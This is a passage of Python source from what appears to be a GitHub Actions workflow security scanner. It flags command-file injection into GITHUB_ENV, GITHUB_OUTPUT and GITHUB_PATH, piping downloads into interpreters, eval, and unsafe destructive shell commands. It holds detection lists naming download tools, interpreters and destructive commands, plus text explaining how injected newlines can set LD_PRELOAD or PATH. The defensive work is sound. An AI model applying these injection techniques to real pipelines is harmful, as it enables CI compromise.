                brace_chars += len(group)
            if _has_shell_brace(group, "{"):
                brace_open = True
                brace_parts = [group]
                brace_chars = len(group)
            closing = _has_shell_brace(group, "}")
            # A `{ ...; } >> $GITHUB_ENV` redirect is outside the group: attach
            # the grouped text to the write so its value is still analysed.
            extra = ("\n".join(brace_parts)[:_MAX_WCMD_VALUE_CHARS]
                     if brace_parts and closing else "")
            group_bodies = [(quoted, text) for quoted, text, pos in bodies
                            if gstart <= pos < gend]
            body_expr = "\n".join(text for _quoted, text in group_bodies if text)
            body_shell = "\n".join(text for quoted, text in group_bodies
                                  if text and not quoted)
            assign = _WCMD_ASSIGN_RE.match(group)
            if assign:
                var = assign.group(1)
                rhs = group[assign.end():]
                contexts = _dangerous_contexts(rhs)
                local[var] = contexts[0] if contexts else None
                if not contexts:
                    for ref in sorted(
                            _shell_var_refs(_strip_single_quoted(rhs))
                            | expression_env_refs(rhs)):
                        src = source_of(ref)
                        if src:
                            local[var] = src
                            break
            for m in _WCMD_DEPRECATED_RE.finditer(group):
                kind = m.group(1).lower()
                target = "SET-ENV" if kind == "env" else "SET-OUTPUT"
                add_reason(target, ("deprecated", kind),
                           _wcmd_base_severity(target, True),
                           f"deprecated:{kind} workflow command")
                if kind == "output":
                    names = vector(target)["names"]
                    name = m.group(2).strip()
                    if name and name not in names:
                        names.append(name)
                consider(target, group[m.end():], group[m.end():])
            stages = _shell_split_spans(group, ("|",))
            for si, (stage, _sstart) in enumerate(stages):
                if group_writes >= _MAX_WCMD_WRITES_PER_GROUP:
                    break
                for target, ref_start, ref_end, via_tee in _wcmd_writes(stage):
                    value = stage[:ref_start] + " " + stage[ref_end:]
                    if via_tee:
                        value = " ".join(
                            text for text, _ in stages[:si]) + " " + value
                    if extra:
                        value += "\n" + extra
                    consider(
                        target,
                        value + ("\n" + body_expr if body_expr else ""),
                        value + ("\n" + body_shell if body_shell else ""))
                    group_writes += 1
                    if group_writes >= _MAX_WCMD_WRITES_PER_GROUP:
                        break
            if closing:
                brace_open = False
                brace_parts = []
                brace_chars = 0
    return {target: data for target, data in vectors.items()
            if data["reasons"]}


def _wcmd_consumer_reasons(job_consumers: dict, step_consumers: dict,
                           job: str, step_id: str,
                           names: list[str]) -> list[str]:
    """Privilege reasons of the work that consumes this step's output(s)."""
    reasons: list[str] = []
    maps = [job_consumers.get(job, {})]
    if step_id:
        maps.append(step_consumers.get((job, step_id), {}))
    for mapping in maps:
        if names:
            for name in names:
                reasons.extend(mapping.get(name, []))
        else:
            for bucket in mapping.values():
                reasons.extend(bucket)
        reasons.extend(mapping.get("*", []))
    return list(dict.fromkeys(reasons))


_WCMD_IMPACT = {
    "GITHUB_ENV": (
        "A newline in the value becomes a new NAME=value line, so an attacker "
        "can set arbitrary environment variables for every later step in the "
        "job (NODE_OPTIONS, LD_PRELOAD, PATH, ...) and poison later jobs that "
        "trust them."),
    "GITHUB_OUTPUT": (
        "A newline in the value forges additional step/job outputs; downstream "
        "work that consumes them acts on attacker-chosen values."),
    "GITHUB_PATH": (
        "A newline in the value prepends attacker-chosen directories to PATH, "
        "so a later step executes an attacker-supplied binary."),
}
_WCMD_DEPRECATED_DESC = (
    "The ::set-env::/::set-output:: workflow commands were removed by GitHub "
    "because their values were injected into the runner's environment/outputs "
    "exactly like a command file write. Use $GITHUB_ENV/$GITHUB_OUTPUT with a "
    "constant value or a random-delimiter heredoc instead.")


def _check_workflow_command_injection(docs: dict[str, dict]) -> list[dict]:
    """Flag untrusted values written into workflow command files (PW-WCMD-*).

    One finding per (step, write target), merging every reason:
    - direct: an attacker-controlled ``${{ ... }}`` context is written;
    - indirect: a shell variable carrying one is written (MEDIUM -- a
      multiline value still injects; the safe form is a heredoc with a random
      delimiter);
    - privileged-consumer: an ``$GITHUB_OUTPUT`` value consumed by deploy/
      publish/release-like, environment-gated or write-permissioned work.

    ``$GITHUB_STEP_SUMMARY`` is deliberately not a target (display only), and
    ``::set-env::``/``::set-output::`` are reported as deprecated commands.
    """
    entries: list[tuple[tuple, dict]] = []
    for path in sorted(docs):
        doc = _as_dict(docs[path])
        workflow_env = _as_dict(doc.get("env"))
        job_consumers, step_consumers = _output_consumer_privileges(doc)
        for job_name, job_def in _iter_jobs(doc):
            job_env = {**workflow_env, **_as_dict(job_def.get("env"))}
            for idx, step in _iter_steps(job_def):
                run = _as_str(step.get("run"))
                if not run:
                    continue
                taint = _tainted_env({**job_env, **_as_dict(step.get("env"))})
                step_id = _as_str(step.get("id")).strip()
                label = _as_str(step.get("name")).strip() or f"step[{idx}]"
                for target, data in _collect_wcmd_vectors(run, taint).items():
                    reasons = data["reasons"]
                    if target in ("GITHUB_OUTPUT", "SET-OUTPUT"):
                        privileged = _wcmd_consumer_reasons(
                            job_consumers, step_consumers, job_name, step_id,
                            data["names"])
                        if privileged:
                            reasons[("privileged-consumer", "output")] = {
                                "severity": ("HIGH" if target == "GITHUB_OUTPUT"
                                             else "MEDIUM"),
                                "texts": [f"privileged consumer: {r}"
                                          for r in privileged],
                            }
                    severity = min((r["severity"] for r in reasons.values()),
                                   key=lambda s: _SEV_ORDER[s])
                    location = f"{path}::{_clip(job_name)}::step[{idx}]"
                    target_label = _WCMD_TARGET_LABEL[target]
                    if target in ("SET-ENV", "SET-OUTPUT"):
                        desc = _WCMD_DEPRECATED_DESC
                    else:
                        desc = (
                            f"Step '{_clip(label)}' writes an attacker-influenced "
                            f"value to {target_label} in a run: block. "
                            + _WCMD_IMPACT[target]
                            + " Never splice untrusted context into a command "
                            "file: write constant values, or use a heredoc with a "
                            "random delimiter and pass the value through an env "
                            "var without interpolating it into the script.")
                    texts = [text for _key, entry in sorted(reasons.items())
                             for text in entry["texts"]]
                    evidence = (
                        f"step={_clip(label)}  target={target_label}  "
                        f"reasons={_clip('; '.join(texts), _MAX_WCMD_REASON_CHARS)}")
                    if data["names"]:
                        evidence += f"  outputs={data['names'][:5]}"
                    entries.append((
                        (path, job_name, idx, _WCMD_TARGET_RANK[target]),
                        _finding(
                            "", severity, "script-injection",
                            f"Workflow command file injection ({target_label}): "
                            f"{location}",
                            desc[:_MAX_WCMD_TEXT_CHARS], location, evidence),
                    ))
    entries.sort(key=lambda e: e[0])
    findings: list[dict] = []
    for i, (_key, finding) in enumerate(entries[:_MAX_WCMD_FINDINGS], 1):
        finding["id"] = f"PW-WCMD-{i:03d}"
        findings.append(finding)
    if len(entries) > _MAX_WCMD_FINDINGS:
        findings[-1]["evidence"] += (
            f"  (finding cap {_MAX_WCMD_FINDINGS} reached: "
            f"{len(entries) - _MAX_WCMD_FINDINGS} more not reported)")
    return findings


# ── shell hygiene in run: blocks (PW-SH) ────────────────────────────────────

_MAX_SH_FINDINGS = 100
_MAX_SH_REASONS = 20
_MAX_SH_REASON_CHARS = 800
_MAX_SH_STAGE_CHARS = 4096
_MAX_SH_EVAL_CHARS = 2048
_MAX_SH_WORDS = 200
_MAX_SH_ARGS = 40
_MAX_SHCHECK_ROWS = 100
_MAX_SHCHECK_ROWS_PER_RUN = 20
_MAX_SHCHECK_BYTES = 65_536
_MAX_SHCHECK_RUNS = 50
_SHCHECK_TIMEOUT = 5
_SHCHECK_TOTAL_SECONDS = 30
_SHCHECK_MSG_CHARS = 300

# A download command piped into an interpreter is remote code execution with
# the runner as the execution host -- the shell equivalent of running a
# stranger's binary.
_SH_DOWNLOAD_CMDS = frozenset({
    "curl", "wget", "fetch", "http", "httpie", "iwr", "irm",
    "invoke-webrequest", "invoke-restmethod", "start-bitstransfer",
})
_SH_INTERPRETER_CMDS = frozenset({
    "bash", "sh", "zsh", "dash", "ksh", "fish", "python", "python2",
    "python3", "perl", "ruby", "node", "php", "iex", "invoke-expression",
    "powershell", "pwsh",
})
_SH_EVAL_CMDS = frozenset({"eval", "iex", "invoke-expression"})
# Words that can precede the real command without changing what it is.
_SH_COMMAND_PREFIXES = frozenset({
    "sudo", "doas", "command", "builtin", "env", "time", "nohup", "exec",
    "nice", "ionice", "stdbuf", "xargs",
})
# Options of a prefix command that consume the following word as their value
# (sudo -u root bash must still find bash). Per prefix: -n means different
# things to sudo and nice.
_SH_PREFIX_ARG_OPTS = {
    "sudo": frozenset({"-u", "-g", "-p", "-C", "-h", "-r", "-t", "-U",
                       "--user", "--group", "--prompt", "--chdir", "--host",
                       "--role", "--type", "--other-user"}),
    "doas": frozenset({"-u", "-C"}),
    "env": frozenset({"-u", "-C", "-S", "--unset", "--chdir",
                      "--split-string"}),
    "nice": frozenset({"-n", "--adjustment"}),
    "ionice": frozenset({"-c", "-n", "-p", "-t"}),
    "xargs": frozenset({"-I", "-n", "-P", "-L", "-s", "-d", "-E", "-a", "-e"}),
    "stdbuf": frozenset({"-i", "-o", "-e"}),
    "exec": frozenset({"-a"}),
    "time": frozenset({"-f", "-o"}),
}
_SH_DECLARATIONS = frozenset({"export", "local", "readonly", "declare",
                              "typeset"})
_SH_KEYWORDS = frozenset({
    "if", "then", "else", "elif", "while", "until", "do", "done", "for",
    "in", "case", "esac", "fi", "{", "}", "(", ")", "!", "function",
})
_SH_DESTRUCTIVE_CMDS = frozenset({
    "rm", "rmdir", "mv", "cp", "chmod", "chown", "shred", "dd", "truncate",
})
_SH_ASSIGN_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)=")
_PWEXPR_RE = re.compile(r"__PWEXPR([0-9]+)__")
_SH_KIND_LABEL = {
    "pipe": "remote-code pipe",
    "eval": "eval",
    "cd": "directory injection",
    "unquoted": "unquoted expansion",
    "sudo": "sudo",
    "shellcheck": "shellcheck",
}


def _sh_expr_contexts(expr: str) -> list[str]:
    """Dangerous contexts in one expression body (same classifier as PW-09)."""
    return _dangerous_contexts("${{ " + expr + " }}")


def _mask_expressions(text: str) -> tuple[str, list[str]]:
    """Replace every ``${{ ... }}`` with a word-safe placeholder.

    GitHub substitutes expressions before the shell runs, so the shell-level
    checks treat each one as a single opaque word; the bodies are returned in
    placeholder order for the rules that need to inspect them. Linear scan
    with the same quote-aware closer as the rest of the expression handling.
    """
    out: list[str] = []
    exprs: list[str] = []
    i, n = 0, len(text)
    while i < n:
        start = text.find("${{", i)
        if start < 0:
            out.append(text[i:])
            break
        end = _expr_close(text, start)
        if end < 0:
            out.append(text[i:])
            break
        out.append(text[i:start])
        exprs.append(text[start + 3:end])
        out.append(f"__PWEXPR{len(exprs) - 1}__")
        i = end + 2
    return "".join(out), exprs


def _sh_continues(line: str) -> bool:
    """A line whose trailing ``|``/``|&``/``||``/``&&`` continues on the next.

    Backslash continuations are already joined by ``_iter_heredoc_lines``;
    this covers the bare-operator form. The operator must be outside quotes.
    """
    stripped = line.rstrip()
    if not stripped:
        return False
    if stripped.endswith("&&") or stripped.endswith("|&"):
        idx = len(stripped) - 2
    elif stripped[-1] == "|":
        idx = len(stripped) - 1
    else:
        return False
    return any(start <= idx < end for start, end in _unquoted_spans(stripped))


def _sh_group_spans(text: str) -> list[tuple[str, int]]:
    """Split a line into command groups, quote-aware.

    Separators are ``;``, ``&&``, ``||`` and a *standalone* ``&``. The ``&``
    in ``|&``, ``>&`` (redirect) and ``&>``/``&>>`` (redirect shorthand) is
    part of the token, not a command separator.
    """
    parts: list[tuple[str, int]] = []
    buf: list[str] = []
    start = 0
    quote = None
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if quote:
            buf.append(ch)
            if ch == quote:
                if quote == "'" and i + 1 < n and text[i + 1] == "'":
                    buf.append(text[i + 1])
                    i += 2
                    continue
                quote = None
            elif ch == "\\" and quote == '"' and i + 1 < n:
                buf.append(text[i + 1])
                i += 2
                continue
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            buf.append(ch)
            i += 1
            continue
        if ch == "\\" and i + 1 < n:
            buf.append(ch)
            buf.append(text[i + 1])
            i += 2
            continue
        skip = 0
        if ch == ";":
            skip = 1
        elif ch == "&":
            prev = text[i - 1] if i else ""
            nxt = text[i + 1] if i + 1 < n else ""
            if nxt == "&":
                skip = 2
            elif prev == "|" or prev == ">" or nxt == ">":
                buf.append(ch)
                i += 1
                continue
            else:
                skip = 1
        elif ch == "|" and text.startswith("||", i):
            skip = 2
        if skip:
            parts.append(("".join(buf), start))
            buf = []
            i += skip
            start = i
            continue
        buf.append(ch)
        i += 1
    parts.append(("".join(buf), start))
    return parts


def _sh_logical_lines(run: str):
    """(logical command line, heredoc bodies) with pipeline continuations joined."""
    pending = ""
    pending_bodies: list = []
    for line, bodies in _iter_heredoc_lines(run):
        if pending:
            line = pending + line
            bodies = pending_bodies + bodies
            pending, pending_bodies = "", []
        if _sh_continues(line):
            pending = line.rstrip() + " "
            pending_bodies = bodies
            continue
        yield line, bodies
    if pending:
        yield pending, pending_bodies


def _sh_unclosed_group(text: str) -> bool:
    """True when a ``{`` or ``(`` opened in this command group is still open.

    Used to keep the pipeline-source state across the ``;`` inside
    ``{ curl ...; } | bash`` and ``(curl ...; echo) | bash`` without carrying
    it across unrelated commands (``curl x; bash script.sh``).
    """
    depth = {"{": 0, "(": 0}
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if ch in ("'", '"'):
            i = _skip_quoted(text, i)
        elif ch == "$" and text.startswith("${{", i):
            end = _expr_close(text, i)
            i = end + 2 if end >= 0 else n
        elif ch == "\\":
            i += 2
        else:
            if ch in depth:
                depth[ch] += 1
            elif ch == "}":
                depth["{"] = max(0, depth["{"] - 1)
            elif ch == ")":
                depth["("] = max(0, depth["("] - 1)
            i += 1
    return depth["{"] > 0 or depth["("] > 0


def _sh_stage_download(words: list[tuple[str, int, int]]) -> Optional[str]:
    """Download command at the source of a stage, including ``( )``/``$( )``.

    ``(curl x)``, ``$(curl x)``, ``echo $(curl x)`` and backticks all feed the
    stage from a download; a plain argument (``echo curl``) does not.
    """
    for raw, _start, _end in words[:_MAX_SH_ARGS]:
        token = raw.lstrip("\"'").lower()
        for marker in ("$(", "<(", "`", "("):
            if not token.startswith(marker):
                continue
            rest = token[len(marker):].lstrip("({")
            parts = rest.split()
            if parts:
                name = _sh_cmd_name(parts[0])
                if name in _SH_DOWNLOAD_CMDS:
                    return name
            break
    return None


def _shell_words(stage: str,
                 limit: int = _MAX_SH_WORDS) -> list[tuple[str, int, int]]:
    """(raw word, start, end) for one shell stage, quote-aware and linear.

    Quotes and backslashes are kept in the word text (callers strip them when
    they need a bare command name); whitespace inside quotes does not split.
    """
    words: list[tuple[str, int, int]] = []
    i, n = 0, len(stage)
    while i < n and len(words) < limit:
        while i < n and stage[i].isspace():
            i += 1
        if i >= n:
            break
        start = i
        quote = None
        while i < n:
            ch = stage[i]
            if quote:
                if ch == quote:
                    if quote == "'" and i + 1 < n and stage[i + 1] == "'":
                        i += 2
                        continue
                    quote = None
                elif ch == "\\" and quote == '"':
                    i += 2
                    continue
            elif ch in ("'", '"'):
                quote = ch
            elif ch == "\\":
                i += 2
                continue
            elif ch.isspace():
                break
            i += 1
        words.append((stage[start:i], start, i))
    return words


def _sh_cmd_name(raw: str) -> str:
    """Bare command name: quotes stripped, directory and .exe removed."""
    name = raw.strip().strip("\"'").lower()
    if name.endswith(".exe"):
        name = name[:-4]
    return name.replace("\\", "/").rsplit("/", 1)[-1]


def _sh_command(
        words: list[tuple[str, int, int]]
) -> tuple[Optional[str], int, list[str]]:
    """(command name, word index, consumed prefixes) of a simple command.

    Prefix commands are transparent, including their options: ``sudo -E
    bash``, ``sudo -u root bash``, ``xargs -0 bash`` and ``env -i bash`` all
    resolve to ``bash`` (the options of a prefix are skipped, and the ones
    that take a value consume the next word too).
    """
    prefixes: list[str] = []
    idx, n = 0, len(words)
    while idx < n:
        raw = words[idx][0]
        low = raw.strip("\"'").lower()
        if _SH_ASSIGN_RE.match(raw):
            idx += 1
            continue
        if low in _SH_KEYWORDS:
            idx += 1
            continue
        if low in _SH_COMMAND_PREFIXES:
            prefixes.append(low)
            idx += 1
            arg_opts = _SH_PREFIX_ARG_OPTS.get(low, frozenset())
            while idx < n:
                opt = words[idx][0].strip("\"'")
                if not opt.startswith("-") or opt == "-":
                    break
                idx += 1
                if opt in arg_opts and idx < n:
                    idx += 1
            continue
        return _sh_cmd_name(raw), idx, prefixes
    return None, len(words), prefixes


def _unquoted_var_refs(token: str) -> list[str]:
    """Shell variable names expanded outside any quoting in one word.

    ``"$A"`` is quoted (no word splitting), ``'$A'`` is literal, ``$A`` and
    ``${A}/x`` are not. ``$@``/``$*``/``$1`` are reported with their sigil.
    """
    refs: list[str] = []
    i, n = 0, len(token)
    quote = None
    while i < n:
        ch = token[i]
        if quote:
            if ch == quote:
                if quote == "'" and i + 1 < n and token[i + 1] == "'":
                    i += 2
                    continue
                quote = None
            elif ch == "\\" and quote == '"':
                i += 2
                continue
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            i += 1
            continue
        if ch == "\\":
            i += 2
            continue
        if ch == "`":
            refs.append("`")
            i += 1
            continue
        if ch == "$":
            m = _SHELL_VAR_REF_RE.match(token, i)
            if m:
                refs.append(m.group(1))
                i = m.end()
                continue
            if i + 1 < n:
                nxt = token[i + 1]
                if nxt in "@*#?$!-0123456789":
                    refs.append("$" + nxt)
                    i += 2
                    continue
                if nxt == "(":
                    refs.append("$(")
                    i += 2
                    continue
        i += 1
    return refs


def _sh_ref_display(ref: str) -> str:
    """Evidence spelling of a collected ref (``@`` -> ``$@``, ``$(`` -> ``$(...)``)."""
    if ref == "$(":
        return "$(...)"
    if ref == "`":
        return "`...`"
    if ref.startswith("$"):
        return ref
    return "$" + ref


_SH_SPECIAL_PARAM_RE = re.compile(r"\$(?:[@*#?$!-]|[0-9])")


def _shell_param_refs(text: str) -> list[str]:
    """Variable names a shell command can expand, including ``$@``/``$1``.

    Single-quoted spans are removed first (the shell never expands them);
    double quotes are kept because it does. Sorted, so callers that pick the
    first tainted ref are independent of set ordering / hash seed.
    """
    stripped = _strip_single_quoted(text)
    refs = set(_shell_var_refs(stripped))
    refs.update(m.group(0) for m in _SH_SPECIAL_PARAM_RE.finditer(stripped))
    return sorted(refs)


def _sh_track_assignments(group: str, exprs: list[str],
                          local: dict[str, Optional[str]],
                          env_taint: dict[str, str]) -> None:
    """Update in-run taint from leading ``VAR=value`` assignments.

    A safe assignment clears earlier taint (the shell variable is replaced),
    an assignment from an untrusted expression or tainted variable re-taints,
    and an assignment from a download substitution is tainted content.
    ``export``/``local``/``declare`` (with their options) are transparent.
    """
    words = _shell_words(group)
    i = 0
    while i < len(words):
        low = words[i][0].strip("\"'").lower()
        if low in _SH_DECLARATIONS or (i and low.startswith("-")):
            i += 1
            continue
        break
    for raw, _start, _end in words[i:]:
        m = _SH_ASSIGN_RE.match(raw)
        if not m:
            break
        var = m.group(1)
        rhs = raw[m.end():]
        src: Optional[str] = None
        for idx in _PWEXPR_RE.findall(rhs):
            i = int(idx)
            if i < len(exprs):
                ctxs = _sh_expr_contexts(exprs[i])
                if ctxs:
                    src = ctxs[0]
                    break
        if src is None:
            # Sorted: the first tainted source must not depend on set order.
            for ref in sorted(_shell_var_refs(_strip_single_quoted(rhs))):
                if ref in local:
                    if local[ref]:
                        src = local[ref]
                        break
                elif ref in env_taint:
                    src = env_taint[ref]
                    break
        if src is None and ("$(" in rhs or "`" in rhs):
            if _sh_substitution_download(_shell_words(rhs)):
                src = "downloaded content"
        local[var] = src


def _sh_substitution_download(words: list[tuple[str, int, int]]) -> Optional[str]:
    """Download command inside ``<( )`` / ``$( )`` / ``( )`` of a stage.

    Returns the marker plus command (``$(curl``, ``(irm``) so evidence can
    show the form that was actually written.
    """
    for raw, _start, _end in words[:_MAX_SH_ARGS]:
        token = raw.lstrip("\"'").lower()
        for prefix in ("$(", "<(", "`", "("):
            if not token.startswith(prefix):
                continue
            inner = token[len(prefix):]
            if inner.endswith((")", "`")):
                inner = inner[:-1]
            parts = inner.split()
            name = _sh_cmd_name(parts[0]) if parts else ""
            if name in _SH_DOWNLOAD_CMDS:
                return prefix + name
    return None


_FIND_VALUE_OPTS = frozenset({
    "-name", "-iname", "-path", "-ipath", "-regex", "-iregex", "-type",
    "-user", "-group", "-perm", "-size", "-mtime", "-mmin", "-atime",
    "-amin", "-ctime", "-cmin", "-newer", "-anewer", "-cnewer", "-maxdepth",
    "-mindepth", "-printf", "-regextype",
})


def _sh_find_deletes(words: list[tuple[str, int, int]]) -> bool:
    """A find invocation that deletes or executes a destructive command.

    ``-name '-delete'`` is a pattern value, not the action; ``-exec sh -c
    'rm ...'`` is destructive even though the executed binary is a shell.
    """
    low = [w[0].strip("\"'").lower() for w in words]
    i, n = 0, len(low)
    while i < n:
        word = low[i]
        if word in _FIND_VALUE_OPTS:
            i += 2
            continue
        if word == "-delete":
            return True
        if word in ("-exec", "-execdir", "-ok", "-okdir"):
            seg = []
            j = i + 1
            while (j < n and low[j] not in (";", "+", "\\;")
                   and j - i <= 12):
                seg.append(low[j])
                j += 1
            if seg:
                if seg[0] in _SH_DESTRUCTIVE_CMDS:
                    return True
                if seg[0] in _SH_INTERPRETER_CMDS and any(
                        part == "rm" or part.startswith("rm ")
                        for part in seg[1:]):
                    return True
            i = j
            continue
        i += 1
    return False


def _sh_eval_reasons(stage: str, words: list[tuple[str, int, int]], ci: int,
                     exprs: list[str],
                     source_of,
                     add_reason) -> None:
    """Rule 2: eval of a variable or command substitution."""
    arg = stage[words[ci][2]:][:_MAX_SH_EVAL_CHARS]
    if not arg.strip():
        return
    for idx in _PWEXPR_RE.findall(arg):
        i = int(idx)
        if i >= len(exprs):
            continue
        expr = exprs[i]
        ctxs = _sh_expr_contexts(expr)
        key = ("eval", "expr:" + _norm_expr(expr))
        if ctxs:
            add_reason(key, "HIGH", f"eval: ${{ {ctxs[0]} }}")
        else:
            add_reason(key, "MEDIUM", "eval: expression")
    stripped = _strip_single_quoted(arg)
    for ref in _shell_param_refs(arg):
        src = source_of(ref)
        if src:
            add_reason(("eval", "var:" + ref), "HIGH",
                       f"eval: {_sh_ref_display(ref)} (from {src})")
        else:
            add_reason(("eval", "var:" + ref), "MEDIUM",
                       f"eval: {_sh_ref_display(ref)}")
    if "$(" in stripped or "`" in stripped:
        tainted = any(source_of(ref) for ref in _shell_param_refs(arg))
        download = _sh_substitution_download(words[ci + 1:])
        add_reason(("eval", "subst"),
                   "HIGH" if tainted or download else "MEDIUM",
                   "eval: command substitution")


def _sh_cd_reasons(words: list[tuple[str, int, int]], ci: int,
                   exprs: list[str], local: dict[str, Optional[str]],
                   pw09_exprs: set[str], add_reason) -> None:
    """Rule 5, deduped against PW-09: only vectors PW-09 does not own.

    A direct dangerous expression in ``cd`` (or a tainted env var) is already
    reported by PW-09 for this step, so it is skipped here. In-run taint
    (``DIR="${{ ... }}"; cd "$DIR"``) is not visible to PW-09 and is reported.
    """
    for raw, _start, _end in words[ci + 1:ci + 1 + 8]:
        for idx in _PWEXPR_RE.findall(raw):
            i = int(idx)
            if i >= len(exprs):
                continue
            expr = exprs[i]
            ctxs = _sh_expr_contexts(expr)
            if not ctxs:
                continue
            if _norm_expr(expr) in pw09_exprs:
                continue
            add_reason(("cd", "expr:" + _norm_expr(expr)), "HIGH",
                       f"cd: ${{ {ctxs[0]} }}")
        for ref in _shell_var_refs(_strip_single_quoted(raw)):
            if ref in local and local[ref]:
                add_reason(("cd", "var:" + ref), "HIGH",
                           f"cd: ${ref} (from {local[ref]})")


def _collect_shell_vectors(run: str, env_taint: dict[str, str],
                           pw09_exprs: set[str]) -> dict[tuple, dict]:
    """Every PW-SH reason in one run: block, merged by (kind, vector)."""
    reasons: dict[tuple, dict] = {}

    def add_reason(key: tuple, severity: str, text: str) -> None:
        entry = reasons.get(key)
        if entry is None:
            if len(reasons) >= _MAX_SH_REASONS:
                return
            reasons[key] = {"severity": severity, "texts": [text]}
            return
        if _SEV_ORDER[severity] < _SEV_ORDER[entry["severity"]]:
            entry["severity"] = severity
        if text not in entry["texts"] and len(entry["texts"]) < 5:
            entry["texts"].append(text)

    local: dict[str, Optional[str]] = {}

    def source_of(ref: str) -> Optional[str]:
        if ref in local:
            return local[ref]
        return env_taint.get(ref)

    for line, _bodies in _sh_logical_lines(run):
        masked, exprs = _mask_expressions(line)
        download: Optional[str] = None
        for group, _gstart in _sh_group_spans(masked):
            _sh_track_assignments(group, exprs, local, env_taint)
            for stage, _sstart in _shell_split_spans(group, ("|&", "|")):
                stage = stage[:_MAX_SH_STAGE_CHARS]
                words = _shell_words(stage)
                cmd, ci, prefixes = _sh_command(words)
                if cmd is None:
                    continue
                if "sudo" in prefixes or "doas" in prefixes:
                    add_reason(("sudo", cmd), "LOW", f"sudo: {cmd}")
                stage_dl = _sh_stage_download(words)
                if cmd in _SH_DOWNLOAD_CMDS:
                    download = download or cmd
                elif cmd in _SH_INTERPRETER_CMDS:
                    if download:
                        add_reason(("pipe", f"{download}|{cmd}"), "HIGH",
                                   f"pipe: {download} | {cmd}")
                    inner = _sh_substitution_download(words[ci + 1:])
                    if inner:
                        tail = "`" if inner.startswith("`") else ")"
                        add_reason(("pipe", f"{cmd}<{inner}"), "HIGH",
                                   f"substitution: {cmd} {inner} ...{tail}")
                if stage_dl:
                    download = download or stage_dl
                if cmd in _SH_EVAL_CMDS:
                    _sh_eval_reasons(stage, words, ci, exprs, source_of,
                                     add_reason)
                if cmd in ("cd", "pushd"):
                    _sh_cd_reasons(words, ci, exprs, local, pw09_exprs,
                                   add_reason)
                if cmd in _SH_DESTRUCTIVE_CMDS or (
                        cmd == "find"
                        and _sh_find_deletes(words[ci + 1:])):
                    refs: list[str] = []
                    for raw, _start, _end in words[ci + 1:ci + 1 + _MAX_SH_ARGS]:
                        for ref in _unquoted_var_refs(raw):
                            if ref not in refs:
                                refs.append(ref)
                    if refs:
                        add_reason(("unquoted", cmd + ":" + ",".join(refs)),
                                   "MEDIUM",
                                   f"unquoted: {cmd} "
                                   f"{' '.join(_sh_ref_display(r) for r in refs[:5])}")
            # Keep the source state across the `;` inside a brace/subshell
            # group, but not across unrelated commands.
            if not _sh_unclosed_group(group):
                download = None
    return reasons


def _render_shell_finding(path: str, job: str, idx: int,
                          reasons: dict[tuple, dict], step_name: str) -> dict:
    severity = min((r["severity"] for r in reasons.values()),
                   key=lambda s: _SEV_ORDER[s])
    kinds = sorted({key[0] for key in reasons})
    # sudo is a privilege-scope issue; every other reason turns text into
    # executed code. A merged finding takes the category of its reasons.
    category = ("permission-misconfig" if kinds == ["sudo"]
                else "script-injection")
    texts = [t for _key, entry in sorted(reasons.items())
             for t in entry["texts"]]
    location = f"{path}::{_clip(job)}::step[{idx}]"
    labels = " + ".join(_SH_KIND_LABEL.get(k, k) for k in kinds)
    return _finding(
        "", severity, category, f"Shell risk ({labels}): {location}",
        "A run: block uses a shell construct that turns untrusted text into "
        "executed code or performs destructive operations with unsafe "
        "expansion. Treat downloaded content, context values, env vars set "
        "from them and command output as attacker-controlled: never pipe a "
        "download into an interpreter, avoid eval of variable or substituted "
        "content, quote every expansion in destructive commands, and drop "
        "sudo on CI runners.",
        location,
        f"step={_clip(step_name)}  reasons="
        f"{_clip('; '.join(texts), _MAX_SH_REASON_CHARS)}")


def _add_warning(warnings: list[str], text: str) -> None:
    if text not in warnings and len(warnings) < 100:
        warnings.append(text)


def _shellcheck_binary() -> Optional[str]:
    return shutil.which("shellcheck")


def _shellcheck_script(run: str) -> Optional[str]:
    """The run: text handed to shellcheck, or None when over the size cap."""
    masked, _exprs = _mask_expressions(run)
    if len(masked.encode("utf-8", "replace")) > _MAX_SHCHECK_BYTES:
        return None
    return masked


def _shellcheck_run(binary: str, script: str,
                    timeout: float) -> tuple[list[dict], Optional[str]]:
    """Run shellcheck once, bounded; never raises.

    Returns (rows, error). Rows are its JSON objects; error is a short text
    for the report warning when the backend could not produce a result.
    """
    try:
        proc = subprocess.run(
            [binary, "-f", "json", "-s", "bash", "-S", "error", "-"],
            input=script, capture_output=True, text=True,
            timeout=timeout, check=False,
        )
    except subprocess.TimeoutExpired:
        return [], f"timed out after {timeout:g}s on a run: block"
    except OSError as e:
        return [], f"could not run ({e.strerror or e})"
    out = proc.stdout or ""
    if not out.strip():
        if proc.returncode == 0:
            return [], None
        return [], f"exited {proc.returncode} without output"
    try:
        rows = json.loads(out)
    except ValueError:
        return [], "produced invalid JSON"
    if not isinstance(rows, list):
        return [], "produced unexpected output"
    return [row for row in rows if isinstance(row, dict)], None


def _shellcheck_reasons(run: str, binary: str, state: dict,
                        warnings: list[str]) -> list[tuple[tuple, str, str]]:
    """Map shellcheck's error-level rows to PW-SH reasons (MEDIUM)."""
    if state["runs"] >= _MAX_SHCHECK_RUNS:
        if not state["runs_warned"]:
            _add_warning(warnings, "shellcheck backend stopped after "
                         f"{_MAX_SHCHECK_RUNS} run: blocks")
            state["runs_warned"] = True
        return []
    remaining = state["deadline"] - time.monotonic()
    if remaining <= 0:
        if not state["time_warned"]:
            _add_warning(warnings, "shellcheck backend stopped after its "
                         f"{_SHCHECK_TOTAL_SECONDS}s budget")
            state["time_warned"] = True
        return []
    script = _shellcheck_script(run)
    if script is None:
        _add_warning(warnings, "shellcheck skipped a run: block larger than "
                     f"{_MAX_SHCHECK_BYTES} bytes")
        return []
    state["runs"] += 1
    rows, err = _shellcheck_run(binary, script,
                                min(_SHCHECK_TIMEOUT, max(1.0, remaining)))
    if err:
        _add_warning(warnings, f"shellcheck {err}")
        return []
    out: list[tuple[tuple, str, str]] = []
    for row in rows:
        if not isinstance(row, dict):
            continue  # a mocked/foreign row must never crash the backend
        if state["rows"] >= _MAX_SHCHECK_ROWS:
            break
        if row.get("level") != "error":
            continue
        code = row.get("code")
        if not isinstance(code, int):
            continue
        line = row.get("line")
        msg = _as_str(row.get("message"))[:_SHCHECK_MSG_CHARS]
        text = f"SC{code}"
        if isinstance(line, int):
            text += f" line {line}"
        if msg:
            text += f": {msg}"
